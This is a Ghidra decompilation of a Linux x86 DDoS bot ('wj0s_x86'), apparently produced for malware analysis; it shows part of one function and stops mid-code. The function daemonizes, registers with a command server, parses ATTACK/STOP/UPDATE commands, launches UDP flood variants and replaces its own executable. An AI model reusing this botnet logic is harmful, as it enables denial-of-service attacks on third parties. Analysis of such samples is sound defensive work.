/*
 * Decompilato con Ghidra 11.4.3
 * Programma: wj0s_x86
 * Architettura: x86:LE:32:default
 * Filtro funzioni: .*
 */

// Selezione automatica: 113 di 1778 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- FUN_08049b93 @ 08049b93 ----
undefined4 FUN_08049b93(void)

{
  bool bVar1;
  undefined4 uVar2;
  int iVar3;
  uint uVar4;
  int *piVar5;
  undefined1 *puVar6;
  uint uVar7;
  uint uVar8;
  int *in_ECX;
  int iVar9;
  undefined4 extraout_ECX;
  undefined4 extraout_ECX_00;
  undefined4 extraout_ECX_01;
  undefined4 extraout_ECX_02;
  undefined4 extraout_ECX_03;
  undefined4 extraout_ECX_04;
  undefined4 extraout_ECX_05;
  undefined4 extraout_ECX_06;
  undefined4 extraout_ECX_07;
  undefined4 extraout_EDX;
  undefined4 extraout_EDX_00;
  undefined4 *puVar10;
  undefined4 uVar11;
  int *piVar12;
  undefined4 extraout_EDX_01;
  undefined1 *puVar13;
  undefined4 *puVar14;
  int **ppiVar15;
  int in_GS_OFFSET;
  byte bVar16;
  undefined8 uVar17;
  undefined1 auStack_1b4c [8];
  undefined4 *local_1b44;
  undefined *local_1b40;
  char *local_1b3c;
  char *local_1b38;
  char *local_1b34;
  undefined4 *local_1b30;
  int local_1b2c;
  uint *local_1b28;
  int *local_1b24;
  uint local_1b20;
  int local_1b14;
  uint local_1b10;
  undefined4 local_1b0c;
  uint local_1b08 [3];
  undefined1 local_1afc [12];
  undefined4 *local_1af0;
  undefined4 local_1aec;
  undefined *local_1ae8;
  int *local_1ae4;
  undefined4 local_1ae0 [31];
  undefined4 local_1a64;
  undefined4 local_1a5c [8];
  undefined1 local_1a3c [64];
  undefined1 local_19fc [64];
  undefined4 local_19bc [32];
  undefined1 local_193c [256];
  undefined4 local_183c [64];
  undefined1 local_173c [5];
  undefined1 local_1737 [2];
  undefined1 local_1735 [249];
  undefined4 local_163c [128];
  undefined4 local_143c [128];
  int local_123c [135];
  int local_1020;
  undefined1 local_101c;
  int local_20;
  int *local_14;
  
  bVar16 = 0;
  puVar13 = auStack_1b4c;
  iVar9 = *in_ECX;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  piVar5 = (int *)in_ECX[1];
  local_14 = in_ECX;
  FUN_080619ed();
  if ((0 < iVar9) && (*piVar5 != 0)) {
    FUN_0805e3b3(*piVar5);
  }
  FUN_0805e409();
  FUN_08069280(0xd,1,piVar5,piVar5);
  ppiVar15 = &local_1ae4;
  for (iVar9 = 0x22; iVar9 != 0; iVar9 = iVar9 + -1) {
    *ppiVar15 = (int *)0x0;
    ppiVar15 = ppiVar15 + (uint)bVar16 * -2 + 1;
  }
  local_1ae8 = &DAT_0804aa86;
  local_1a64 = 0x10000000;
  FUN_080693c0(0xb,&local_1ae8,0);
  FUN_080693c0(6,&local_1ae8,0);
  FUN_080693c0(7,&local_1ae8,0);
  FUN_080693c0(8,&local_1ae8,0);
  FUN_080693c0(4,&local_1ae8,0);
  iVar9 = FUN_08090480();
  if (-1 < iVar9) {
    if (iVar9 != 0) goto LAB_08049c6d;
    iVar9 = FUN_080913c0();
    if (-1 < iVar9) {
      iVar9 = FUN_08090480();
      if (-1 < iVar9) {
        if (iVar9 == 0) {
          FUN_08093770(0);
          iVar9 = FUN_08092950(&DAT_081453da);
          if (iVar9 < 0) goto LAB_0804a84e;
          uVar17 = FUN_080934c0("/dev/null",2,extraout_ECX,extraout_ECX);
          uVar2 = (undefined4)((ulonglong)uVar17 >> 0x20);
          iVar9 = (int)uVar17;
          if (-1 < iVar9) {
            FUN_080929e0(iVar9,0,extraout_ECX_00,extraout_ECX_00);
            FUN_080929e0(iVar9,1);
            FUN_080929e0(iVar9,2);
            uVar2 = extraout_EDX;
            if (2 < iVar9) {
              FUN_080929c0(iVar9);
              uVar2 = extraout_EDX_00;
            }
          }
          FUN_08069280(0x11,1,uVar2,uVar2);
          FUN_080609d1();
          DAT_08191060 = FUN_0804d97d(0xbbe6);
          if (-1 < DAT_08191060) {
            uVar2 = FUN_08090a30();
            FUN_08060a94(uVar2);
            iVar9 = FUN_08060c6a();
            if (iVar9 == 0) {
              FUN_0804c9be(local_1a3c,0x40,0,0);
              iVar3 = FUN_080922b0(0x54);
              iVar9 = 1;
              if (0 < iVar3) {
                iVar9 = iVar3;
              }
              local_1b20 = FUN_080922b0(0x55);
              uVar4 = FUN_080922b0(0x1e);
              if (((int)local_1b20 < 1) || ((int)uVar4 < 1)) {
                uVar4 = 0;
              }
              else {
                uVar4 = (uint)((ulonglong)local_1b20 * (ulonglong)uVar4) >> 0x14 |
                        (int)((ulonglong)local_1b20 * (ulonglong)uVar4 >> 0x20) << 0xc;
              }
              FUN_08096720(local_193c,0x100,2,0x100,"HELLO|%s|%ld|%u|%u",local_1a3c,iVar9,uVar4,100)
              ;
              FUN_0804dacd(local_1afc,0);
              local_1b3c = "DUPLICATE";
              local_1b40 = &DAT_08128027;
              do {
                while( true ) {
                  *(undefined4 *)(puVar13 + -4) = 0x8049e12;
                  FUN_0804aa15();
                  *(undefined4 **)(puVar13 + -0x10) = local_183c;
                  *(undefined4 *)(puVar13 + -0x14) = 0x8049e21;
                  local_1b24 = (int *)FUN_0804c9fa();
                  uVar4 = 0;
                  puVar14 = local_183c;
                  for (iVar9 = 0x40; iVar9 != 0; iVar9 = iVar9 + -1) {
                    *puVar14 = 0;
                    puVar14 = puVar14 + (uint)bVar16 * -2 + 1;
                  }
                  if (local_1b24 != (int *)0x0) break;
LAB_08049e3c:
                  *(uint *)(puVar13 + -4) = uVar4;
                  *(uint *)(puVar13 + -8) = uVar4;
LAB_08049eaa:
                  *(undefined4 *)(puVar13 + -0xc) = 0;
                  *(undefined1 **)(puVar13 + -0x10) = local_1afc;
                  *(undefined4 *)(puVar13 + -0x14) = 0x8049eb2;
                  FUN_0804daf4();
                }
                *(undefined4 *)(puVar13 + -4) = 0;
                *(undefined4 *)(puVar13 + -8) = 0;
                *(undefined4 *)(puVar13 + -0xc) = 1;
                *(undefined4 *)(puVar13 + -0x10) = 2;
                *(undefined4 *)(puVar13 + -0x14) = 0x8049e4c;
                uVar4 = FUN_080963b0();
                local_1b20 = uVar4;
                if ((int)uVar4 < 0) goto LAB_08049e3c;
                puVar14 = local_1ae0;
                for (iVar9 = 2; iVar9 != 0; iVar9 = iVar9 + -1) {
                  *puVar14 = 0;
                  puVar14 = puVar14 + (uint)bVar16 * -2 + 1;
                }
                local_1ae8 = (undefined *)0x6f1a0002;
                local_1ae4 = local_1b24;
                *(int **)(puVar13 + -4) = local_1b24;
                *(undefined4 *)(puVar13 + -8) = 0x10;
                *(undefined ***)(puVar13 + -0xc) = &local_1ae8;
                *(uint *)(puVar13 + -0x10) = local_1b20;
                *(undefined4 *)(puVar13 + -0x14) = 0x8049e93;
                iVar9 = FUN_08095d00();
                if (iVar9 < 0) {
                  *(uint *)(puVar13 + -0x10) = local_1b20;
                  *(undefined4 *)(puVar13 + -0x14) = 0x8049ea8;
                  FUN_080929c0();
                  goto LAB_08049eaa;
                }
                *(undefined1 **)(puVar13 + -0x10) = local_1afc;
                *(undefined4 *)(puVar13 + -0x14) = 0x8049ec6;
                FUN_0804dba3();
                *(undefined1 **)(puVar13 + -0x10) = local_193c;
                *(undefined4 *)(puVar13 + -0x14) = 0x8049ece;
                uVar2 = FUN_0808e9b0();
                *(undefined4 *)(puVar13 + -8) = uVar2;
                *(undefined1 **)(puVar13 + -0xc) = local_193c;
                *(uint *)(puVar13 + -0x10) = local_1b20;
                *(undefined4 *)(puVar13 + -0x14) = 0x8049ede;
                iVar9 = FUN_0804c239();
                if (-1 < iVar9) {
                  local_1b14 = 0;
                  *(int **)(puVar13 + -4) = &local_1b14;
                  *(undefined4 *)(puVar13 + -8) = 0xff;
                  *(undefined1 **)(puVar13 + -0xc) = local_173c;
                  *(uint *)(puVar13 + -0x10) = local_1b20;
                  *(undefined4 *)(puVar13 + -0x14) = 0x8049f0f;
                  uVar17 = FUN_0804c291();
                  uVar2 = (undefined4)((ulonglong)uVar17 >> 0x20);
                  if (-1 < (int)uVar17) {
                    local_173c[local_1b14] = 0;
                    *(undefined4 *)(puVar13 + -4) = uVar2;
                    *(undefined4 *)(puVar13 + -8) = uVar2;
                    *(char **)(puVar13 + -0xc) = local_1b3c;
                    *(undefined1 **)(puVar13 + -0x10) = local_173c;
                    *(undefined4 *)(puVar13 + -0x14) = 0x8049f36;
                    iVar9 = thunk_FUN_08084380();
                    if (iVar9 == 0) {
                      *(uint *)(puVar13 + -0x10) = local_1b20;
                      *(undefined4 *)(puVar13 + -0x14) = 0x8049f4b;
                      FUN_080929c0();
                      *(undefined4 *)(puVar13 + -0x10) = 0;
                      puVar6 = puVar13;
                      goto LAB_08049fae;
                    }
                    *(int *)(puVar13 + -4) = iVar9;
                    *(int *)(puVar13 + -8) = iVar9;
                    *(undefined **)(puVar13 + -0xc) = local_1b40;
                    *(undefined1 **)(puVar13 + -0x10) = local_173c;
                    *(undefined4 *)(puVar13 + -0x14) = 0x8049f60;
                    local_1b28 = (uint *)thunk_FUN_08084380();
                    if (local_1b28 == (uint *)0x0) {
                      if (DAT_0819211c != 0) goto LAB_08049fb3;
                      DAT_0819211c = 1;
                      *(undefined4 *)(puVar13 + -4) = 0x8049f89;
                      iVar9 = FUN_08090480();
                      if (0 < iVar9) goto LAB_08049fb3;
                      if (iVar9 == -1) goto LAB_08049fb3;
                      *(undefined4 *)(puVar13 + -4) = 0x8049f95;
                      FUN_08060ade();
                      *(undefined4 *)(puVar13 + -4) = 0x8049f9a;
                      FUN_0805f00b();
                      *(undefined4 *)(puVar13 + -4) = 0x8049f9f;
                      FUN_0805f368();
                      *(undefined4 *)(puVar13 + -4) = 0x8049fa4;
                      FUN_080619bb();
                      *(undefined4 *)(puVar13 + -4) = 0x8049fa9;
                      FUN_08052b41();
                      do {
                        *(undefined4 *)(puVar13 + -0x10) = 0;
                        puVar6 = puVar13;
LAB_08049fae:
                        puVar13 = puVar6 + -0x10;
                        *(undefined4 *)(puVar6 + -0x14) = 0x8049fb3;
                        FUN_0808fd10();
LAB_08049fb3:
                        *(undefined4 *)(puVar13 + -4) = 0x8049fb8;
                        uVar4 = FUN_0804da36();
                        local_1b2c = (uVar4 & 0xf) + 10;
                        local_1b34 = "ATTACK|";
                        local_1b38 = "STOP|";
LAB_08049fdc:
                        do {
                          *(undefined4 *)(puVar13 + -0x10) = 0;
                          *(undefined4 *)(puVar13 + -0x14) = 0x8049fe6;
                          piVar5 = (int *)FUN_0808f630();
                          if (local_1b2c <= (int)piVar5 - (int)local_1b28) {
                            local_1020 = 0x474e4950;
                            local_101c = 0;
                            *(int *)(puVar13 + -4) = (int)piVar5 - (int)local_1b28;
                            *(undefined4 *)(puVar13 + -8) = 4;
                            *(int **)(puVar13 + -0xc) = &local_1020;
                            *(uint *)(puVar13 + -0x10) = local_1b20;
                            *(undefined4 *)(puVar13 + -0x14) = 0x804a01f;
                            iVar9 = FUN_0804c239();
                            if (iVar9 < 0) goto LAB_0804a82c;
                            *(undefined4 *)(puVar13 + -4) = 0x804a02f;
                            uVar4 = FUN_0804da36();
                            local_1b2c = (uVar4 & 0xf) + 10;
                            local_1b28 = (uint *)piVar5;
                          }
                          local_1b08[1] = 1;
                          local_1b08[2] = 0;
                          *(undefined4 *)(puVar13 + -0x10) = 8;
                          *(uint **)(puVar13 + -0x14) = local_1b08 + 1;
                          *(undefined4 *)(puVar13 + -0x18) = 0x14;
                          *(undefined4 *)(puVar13 + -0x1c) = 1;
                          *(uint *)(puVar13 + -0x20) = local_1b20;
                          *(undefined4 *)(puVar13 + -0x24) = 0x804a074;
                          FUN_080961a0();
                          *(int **)(puVar13 + -4) = &local_1b14;
                          *(undefined4 *)(puVar13 + -8) = 0xff;
                          *(undefined1 **)(puVar13 + -0xc) = local_173c;
                          *(uint *)(puVar13 + -0x10) = local_1b20;
                          *(undefined4 *)(puVar13 + -0x14) = 0x804a08f;
                          iVar9 = FUN_0804c291();
                        } while ((iVar9 != 0) || (local_1b14 == 0));
                        local_173c[local_1b14] = 0;
                        *(int *)(puVar13 + -4) = local_1b14;
                        *(undefined4 *)(puVar13 + -8) = 7;
                        *(char **)(puVar13 + -0xc) = local_1b34;
                        *(undefined1 **)(puVar13 + -0x10) = local_173c;
                        *(undefined4 *)(puVar13 + -0x14) = 0x804a0bf;
                        iVar9 = FUN_08087140();
                        if (iVar9 != 0) {
                          *(int *)(puVar13 + -4) = iVar9;
                          *(undefined4 *)(puVar13 + -8) = 5;
                          *(char **)(puVar13 + -0xc) = local_1b38;
                          *(undefined1 **)(puVar13 + -0x10) = local_173c;
                          *(undefined4 *)(puVar13 + -0x14) = 0x804a44f;
                          iVar3 = FUN_08087140();
                          if (iVar3 == 0) {
                            piVar5 = &DAT_08192120;
                            *(undefined1 **)(puVar13 + -0x10) = local_1737;
                            *(undefined4 *)(puVar13 + -0x14) = 0x804a46b;
                            iVar9 = FUN_080697a0();
                            piVar12 = (int *)&DAT_08192320;
                            do {
                              iVar3 = piVar5[1];
                              if ((0 < iVar3) && ((iVar9 == 0 || (*piVar5 == iVar9)))) {
                                *(int **)(puVar13 + -4) = piVar12;
                                *(int **)(puVar13 + -8) = piVar12;
                                *(undefined4 *)(puVar13 + -0xc) = 9;
                                *(int *)(puVar13 + -0x10) = iVar3;
                                *(undefined4 *)(puVar13 + -0x14) = 0x804a495;
                                local_1b24 = piVar12;
                                FUN_08069650();
                                *piVar5 = 0;
                                piVar5[1] = 0;
                                piVar12 = local_1b24;
                              }
                              piVar5 = piVar5 + 2;
                            } while (piVar5 != piVar12);
                          }
                          else {
                            *(int *)(puVar13 + -4) = iVar9;
                            *(int *)(puVar13 + -8) = iVar9;
                            *(char **)(puVar13 + -0xc) = "UPDATE";
                            *(undefined1 **)(puVar13 + -0x10) = local_173c;
                            *(undefined4 *)(puVar13 + -0x14) = 0x804a4c0;
                            uVar17 = thunk_FUN_08084380();
                            uVar2 = (undefined4)((ulonglong)uVar17 >> 0x20);
                            if ((int)uVar17 == 0) {
                              puVar14 = &DAT_08192120;
                              do {
                                iVar9 = puVar14[1];
                                if (0 < iVar9) {
                                  *(undefined4 *)(puVar13 + -4) = uVar2;
                                  *(undefined4 *)(puVar13 + -8) = uVar2;
                                  *(undefined4 *)(puVar13 + -0xc) = 9;
                                  *(int *)(puVar13 + -0x10) = iVar9;
                                  *(undefined4 *)(puVar13 + -0x14) = 0x804a4e8;
                                  FUN_08069650();
                                  *puVar14 = 0;
                                  puVar14[1] = 0;
                                  uVar2 = extraout_EDX_01;
                                }
                                puVar14 = puVar14 + 2;
                              } while (puVar14 != (undefined4 *)&DAT_08192320);
                              puVar14 = local_19bc;
                              for (iVar9 = 0x20; iVar9 != 0; iVar9 = iVar9 + -1) {
                                *puVar14 = 0;
                                puVar14 = puVar14 + (uint)bVar16 * -2 + 1;
                              }
                              *(undefined4 *)(puVar13 + -4) = 0x804a519;
                              FUN_0804aa15();
                              local_1b24 = local_1a5c;
                              puVar14 = local_1a5c;
                              for (iVar9 = 8; iVar9 != 0; iVar9 = iVar9 + -1) {
                                *puVar14 = 0;
                                puVar14 = puVar14 + (uint)bVar16 * -2 + 1;
                              }
                              *(undefined **)(puVar13 + -4) = &DAT_08192320;
                              *(undefined **)(puVar13 + -8) = &DAT_08192320;
                              *(undefined4 *)(puVar13 + -0xc) = 0x20;
                              *(int **)(puVar13 + -0x10) = local_1b24;
                              *(undefined4 *)(puVar13 + -0x14) = 0x804a53e;
                              FUN_0804c9be();
                              puVar14 = local_163c;
                              for (iVar9 = 0x80; iVar9 != 0; iVar9 = iVar9 + -1) {
                                *puVar14 = 0;
                                puVar14 = puVar14 + (uint)bVar16 * -2 + 1;
                              }
                              *(undefined4 *)(puVar13 + -8) = 0x1ff;
                              *(undefined4 **)(puVar13 + -0xc) = local_163c;
                              *(char **)(puVar13 + -0x10) = "/proc/self/exe";
                              *(undefined4 *)(puVar13 + -0x14) = 0x804a562;
                              iVar9 = FUN_08093570();
                              if (0 < iVar9) {
                                *(undefined1 *)((int)local_163c + iVar9) = 0;
                              }
                              *(int **)(puVar13 + -0x10) = local_1b24;
                              *(undefined4 *)(puVar13 + -0x14) = 0x804a580;
                              puVar6 = (undefined1 *)FUN_0804c7eb();
                              *(char **)(puVar13 + -0xc) = "bot_debug";
                              *(undefined4 **)(puVar13 + -0x10) = local_163c;
                              *(undefined4 *)(puVar13 + -0x14) = 0x804a597;
                              iVar9 = FUN_08084a50();
                              if (iVar9 != 0) {
                                *(int *)(puVar13 + -4) = iVar9;
                                *(int *)(puVar13 + -8) = iVar9;
                                *(undefined1 **)(puVar13 + -0xc) = puVar6;
                                puVar6 = local_19fc;
                                *(char **)(puVar13 + -0x10) = "%s_debug";
                                *(undefined4 *)(puVar13 + -0x14) = 0x40;
                                *(undefined4 *)(puVar13 + -0x18) = 2;
                                *(undefined4 *)(puVar13 + -0x1c) = 0x40;
                                *(undefined1 **)(puVar13 + -0x20) = puVar6;
                                *(undefined4 *)(puVar13 + -0x24) = 0x804a5ba;
                                iVar9 = FUN_08096720();
                              }
                              *(int *)(puVar13 + -4) = iVar9;
                              *(int *)(puVar13 + -8) = iVar9;
                              local_1b24 = (int *)&DAT_081280de;
                              *(undefined **)(puVar13 + -0xc) = &DAT_081280de;
                              *(undefined1 **)(puVar13 + -0x10) = puVar6;
                              *(undefined4 *)(puVar13 + -0x14) = 0x804a5d2;
                              iVar9 = FUN_0804d638();
                              if (iVar9 < 1) {
                                *(int **)(puVar13 + -4) = local_1b24;
                                *(undefined1 **)(puVar13 + -8) = puVar6;
                                *(undefined4 *)(puVar13 + -0xc) = 0xe34;
                                *(undefined4 **)(puVar13 + -0x10) = local_19bc;
                                *(undefined4 *)(puVar13 + -0x14) = 0x804a60c;
                                iVar9 = FUN_0804cdfe();
                                if (iVar9 < 1) goto LAB_08049fdc;
                              }
                              *(int **)(puVar13 + -0x10) = local_1b24;
                              *(undefined4 *)(puVar13 + -0x14) = 0x804a5e7;
                              iVar9 = FUN_0804d5a6();
                              if (iVar9 != 0) {
                                *(uint *)(puVar13 + -0x10) = local_1b20;
                                *(undefined4 *)(puVar13 + -0x14) = 0x804a632;
                                FUN_080929c0();
                                *(undefined4 *)(puVar13 + -0x14) = 0x804a637;
                                FUN_0805f32e();
                                *(undefined4 *)(puVar13 + -0x14) = 0x804a63c;
                                FUN_0805f567();
                                puVar14 = local_143c;
                                for (iVar9 = 0x80; iVar9 != 0; iVar9 = iVar9 + -1) {
                                  *puVar14 = 0;
                                  puVar14 = puVar14 + (uint)bVar16 * -2 + 1;
                                }
                                *(undefined4 *)(puVar13 + -8) = 0x1ff;
                                *(undefined4 **)(puVar13 + -0xc) = local_143c;
                                *(char **)(puVar13 + -0x10) = "/proc/self/exe";
                                *(undefined4 *)(puVar13 + -0x14) = 0x804a65a;
                                iVar9 = FUN_08093570();
                                if (0 < iVar9) {
                                  *(undefined1 *)((int)local_143c + iVar9) = 0;
                                  *(int *)(puVar13 + -4) = iVar9;
                                  *(int *)(puVar13 + -8) = iVar9;
                                  *(undefined4 *)(puVar13 + -0xc) = 0;
                                  *(undefined4 **)(puVar13 + -0x10) = local_143c;
                                  *(undefined4 *)(puVar13 + -0x14) = 0x804a677;
                                  iVar9 = FUN_080934c0();
                                  if (iVar9 != -1) {
                                    local_1b28 = local_1b08;
                                    local_1b08[0] = 0;
                                    *(undefined4 *)(puVar13 + -4) = 0;
                                    *(uint **)(puVar13 + -8) = local_1b28;
                                    *(undefined4 *)(puVar13 + -0xc) = 0x80046601;
                                    *(int *)(puVar13 + -0x10) = iVar9;
                                    *(undefined4 *)(puVar13 + -0x14) = 0x804a6a2;
                                    iVar3 = FUN_08094990();
                                    if (iVar3 == 0) {
                                      local_1b08[0] = local_1b08[0] & 0xffffffcf;
                                      *(undefined4 *)(puVar13 + -4) = extraout_ECX_04;
                                      *(uint **)(puVar13 + -8) = local_1b28;
                                      *(undefined4 *)(puVar13 + -0xc) = 0x40046602;
                                      *(int *)(puVar13 + -0x10) = iVar9;
                                      *(undefined4 *)(puVar13 + -0x14) = 0x804a6c3;
                                      FUN_08094990();
                                    }
                                    *(int *)(puVar13 + -0x10) = iVar9;
                                    *(undefined4 *)(puVar13 + -0x14) = 0x804a6cf;
                                    FUN_080929c0();
                                  }
                                  *(int *)(puVar13 + -4) = iVar9;
                                  *(int *)(puVar13 + -8) = iVar9;
                                  *(undefined4 **)(puVar13 + -0xc) = local_143c;
                                  *(char **)(puVar13 + -0x10) = "%s.bak";
                                  local_1b28 = (uint *)local_123c;
                                  *(undefined4 *)(puVar13 + -0x14) = 0x21c;
                                  *(undefined4 *)(puVar13 + -0x18) = 2;
                                  *(undefined4 *)(puVar13 + -0x1c) = 0x21c;
                                  *(uint **)(puVar13 + -0x20) = local_1b28;
                                  *(undefined4 *)(puVar13 + -0x24) = 0x804a6fa;
                                  FUN_08096720();
                                  *(uint **)(puVar13 + -0xc) = local_1b28;
                                  *(undefined4 **)(puVar13 + -0x10) = local_143c;
                                  *(undefined4 *)(puVar13 + -0x14) = 0x804a709;
                                  FUN_0806b020();
                                  *(undefined4 *)(puVar13 + -0xc) = 0;
                                  *(int **)(puVar13 + -0x10) = local_1b24;
                                  *(undefined4 *)(puVar13 + -0x14) = 0x804a718;
                                  uVar4 = FUN_080934c0();
                                  *(undefined4 *)(puVar13 + -8) = 0x1ed;
                                  *(undefined4 *)(puVar13 + -0xc) = 0x241;
                                  *(undefined4 **)(puVar13 + -0x10) = local_143c;
                                  *(undefined4 *)(puVar13 + -0x14) = 0x804a72d;
                                  uVar7 = FUN_080934c0();
                                  uVar8 = uVar7 | uVar4;
                                  if ((int)uVar8 < 0) {
                                    if ((int)uVar4 < 0) {
                                      if (-1 < (int)uVar7) {
                                        *(uint *)(puVar13 + -0x10) = uVar7;
                                        goto LAB_0804a7e9;
                                      }
                                    }
                                    else {
                                      *(uint *)(puVar13 + -0x10) = uVar4;
LAB_0804a7e9:
                                      *(undefined4 *)(puVar13 + -0x14) = 0x804a7ee;
                                      uVar8 = FUN_080929c0();
                                    }
                                    *(uint *)(puVar13 + -4) = uVar8;
                                    *(uint *)(puVar13 + -8) = uVar8;
                                    *(undefined4 **)(puVar13 + -0xc) = local_143c;
                                    *(uint **)(puVar13 + -0x10) = local_1b28;
                                    *(undefined4 *)(puVar13 + -0x14) = 0x804a805;
                                    FUN_0806b020();
                                    *(int **)(puVar13 + -0x10) = local_1b24;
                                    *(undefined4 *)(puVar13 + -0x14) = 0x804a811;
                                    FUN_08093790();
                                  }
                                  else {
                                    while( true ) {
                                      local_1b28 = (uint *)&local_1020;
                                      *(uint *)(puVar13 + -4) = uVar8;
                                      *(undefined4 *)(puVar13 + -8) = 0x1000;
                                      *(uint **)(puVar13 + -0xc) = local_1b28;
                                      *(uint *)(puVar13 + -0x10) = uVar4;
                                      *(undefined4 *)(puVar13 + -0x14) = 0x804a753;
                                      iVar9 = FUN_08093540();
                                      if (iVar9 < 1) break;
                                      *(undefined4 *)(puVar13 + -4) = extraout_ECX_05;
                                      *(int *)(puVar13 + -8) = iVar9;
                                      *(uint **)(puVar13 + -0xc) = local_1b28;
                                      *(uint *)(puVar13 + -0x10) = uVar7;
                                      *(undefined4 *)(puVar13 + -0x14) = 0x804a769;
                                      uVar8 = FUN_08093a10();
                                    }
                                    *(uint *)(puVar13 + -0x10) = uVar4;
                                    *(undefined4 *)(puVar13 + -0x14) = 0x804a779;
                                    FUN_080929c0();
                                    *(uint *)(puVar13 + -0x10) = uVar7;
                                    *(undefined4 *)(puVar13 + -0x14) = 0x804a781;
                                    FUN_080929c0();
                                    *(int **)(puVar13 + -0x10) = local_1b24;
                                    *(undefined4 *)(puVar13 + -0x14) = 0x804a793;
                                    FUN_08093790();
                                    *(int **)(puVar13 + -0x10) = local_123c;
                                    *(undefined4 *)(puVar13 + -0x14) = 0x804a7a1;
                                    FUN_08093790();
                                    local_1aec = 0;
                                    uVar2 = extraout_ECX_06;
                                    local_1af0 = local_143c;
                                    if (-1 < DAT_08191060) {
                                      *(int *)(puVar13 + -0x10) = DAT_08191060;
                                      *(undefined4 *)(puVar13 + -0x14) = 0x804a7c3;
                                      FUN_080929c0();
                                      uVar2 = extraout_ECX_07;
                                    }
                                    *(undefined4 *)(puVar13 + -4) = uVar2;
                                    *(undefined4 *)(puVar13 + -8) = uVar2;
                                    *(undefined4 ***)(puVar13 + -0xc) = &local_1af0;
                                    *(undefined4 **)(puVar13 + -0x10) = local_143c;
                                    *(undefined4 *)(puVar13 + -0x14) = 0x804a7d5;
                                    FUN_0808ff90();
                                  }
                                }
                                break;
                              }
                              *(int **)(puVar13 + -0x10) = local_1b24;
                              *(undefined4 *)(puVar13 + -0x14) = 0x804a824;
                              FUN_08093790();
                            }
                          }
                          goto LAB_08049fdc;
                        }
                        piVar5 = local_123c;
                        for (iVar9 = 8; iVar9 != 0; iVar9 = iVar9 + -1) {
                          *piVar5 = 0;
                          piVar5 = piVar5 + (uint)bVar16 * -2 + 1;
                        }
                        piVar5 = &local_1020;
                        for (iVar9 = 0x40; iVar9 != 0; iVar9 = iVar9 + -1) {
                          *piVar5 = 0;
                          piVar5 = piVar5 + (uint)bVar16 * -2 + 1;
                        }
                        local_1b10 = 0;
                        local_1b0c = 0;
                        local_1b08[0] = 0;
                        *(int **)(puVar13 + -4) = piVar5;
                        *(uint **)(puVar13 + -8) = local_1b08;
                        *(undefined4 **)(puVar13 + -0xc) = &local_1b0c;
                        *(uint **)(puVar13 + -0x10) = &local_1b10;
                        local_1b24 = &local_1020;
                        *(int **)(puVar13 + -0x14) = local_1b24;
                        *(int **)(puVar13 + -0x18) = local_123c;
                        *(char **)(puVar13 + -0x1c) = "%31[^|]|%255[^|]|%d|%d|%d";
                        *(undefined1 **)(puVar13 + -0x20) = local_1735;
                        *(undefined4 *)(puVar13 + -0x24) = 0x804a137;
                        iVar9 = FUN_0806af70();
                        if (iVar9 < 4) goto LAB_08049fdc;
                        puVar14 = &DAT_08192120;
                        puVar10 = (undefined4 *)&DAT_08192320;
                        bVar1 = false;
                        local_1b30 = puVar14;
                        do {
                          iVar9 = puVar14[1];
                          if (0 < iVar9) {
                            local_1b44 = puVar10;
                            *(undefined4 **)(puVar13 + -4) = puVar10;
                            *(undefined4 **)(puVar13 + -8) = puVar10;
                            *(undefined4 *)(puVar13 + -0xc) = 0;
                            *(int *)(puVar13 + -0x10) = iVar9;
                            *(undefined4 *)(puVar13 + -0x14) = 0x804a16c;
                            iVar9 = FUN_08069650();
                            puVar10 = local_1b44;
                            if (iVar9 == 0) {
                              bVar1 = true;
                            }
                            else {
                              puVar14[1] = 0;
                              *puVar14 = 0;
                            }
                          }
                          puVar14 = puVar14 + 2;
                        } while (puVar14 != puVar10);
                        if (bVar1) goto LAB_08049fdc;
                        *(undefined4 *)(puVar13 + -4) = 0x804a19b;
                        iVar9 = FUN_08090480();
                        if (iVar9 != 0) {
                          if ((0 < iVar9) && (iVar3 = 0, 0 < (int)local_1b08[0])) {
                            do {
                              if ((&DAT_08192124)[iVar3 * 2] == 0) {
                                (&DAT_08192124)[iVar3 * 2] = iVar9;
                                local_1b30[iVar3 * 2] = local_1b08[0];
                                break;
                              }
                              iVar3 = iVar3 + 1;
                            } while (iVar3 != 0x40);
                          }
                          goto LAB_08049fdc;
                        }
                        *(int **)(puVar13 + -0x10) = local_1b24;
                        *(undefined4 *)(puVar13 + -0x14) = 0x804a1b9;
                        uVar2 = FUN_08051cda();
                        *(char **)(puVar13 + -0xc) = "udpflood";
                        *(int **)(puVar13 + -0x10) = local_123c;
                        *(undefined4 *)(puVar13 + -0x14) = 0x804a1ca;
                        iVar9 = thunk_FUN_08084380();
                        if (iVar9 == 0) {
                          *(int **)(puVar13 + -4) = local_123c;
                          *(undefined4 *)(puVar13 + -8) = local_1b0c;
                          *(uint *)(puVar13 + -0xc) = local_1b10 & 0xffff;
                          *(undefined4 *)(puVar13 + -0x10) = uVar2;
                          *(undefined4 *)(puVar13 + -0x14) = 0x804a1e6;
                          FUN_08051da2();
                        }
                        else {
                          *(undefined4 *)(puVar13 + -4) = extraout_ECX_01;
                          *(undefined4 *)(puVar13 + -8) = extraout_ECX_01;
                          *(char **)(puVar13 + -0xc) = "udpplain";
                          *(int **)(puVar13 + -0x10) = local_123c;
                          *(undefined4 *)(puVar13 + -0x14) = 0x804a1fa;
                          uVar17 = thunk_FUN_08084380();
                          iVar9 = (int)uVar17;
                          if (iVar9 == 0) {
                            *(int *)(puVar13 + -4) = (int)((ulonglong)uVar17 >> 0x20);
                            *(undefined4 *)(puVar13 + -8) = local_1b0c;
                            *(uint *)(puVar13 + -0xc) = local_1b10 & 0xffff;
                            *(undefined4 *)(puVar13 + -0x10) = uVar2;
                            *(undefined4 *)(puVar13 + -0x14) = 0x804a216;
                            FUN_08051e7f();
                          }
                          else {
                            *(int *)(puVar13 + -4) = iVar9;
                            *(int *)(puVar13 + -8) = iVar9;
                            *(char **)(puVar13 + -0xc) = "udpbypass";
                            *(int **)(puVar13 + -0x10) = local_123c;
                            *(undefined4 *)(puVar13 + -0x14) = 0x804a22a;
                            iVar9 = thunk_FUN_08084380();
                            if (iVar9 == 0) {
                              *(undefined4 *)(puVar13 + -4) = 0;
                              *(undefined4 *)(puVar13 + -8) = local_1b0c;
                              *(uint *)(puVar13 + -0xc) = local_1b10 & 0xffff;
                              *(undefined4 *)(puVar13 + -0x10) = uVar2;
                              *(undefined4 *)(puVar13 + -0x14) = 0x804a246;
                              FUN_08051f5c();
                            }
                            else {
                              *(int *)(puVar13 + -4) = iVar9;
                              *(int *)(puVar13 + -8) = iVar9;
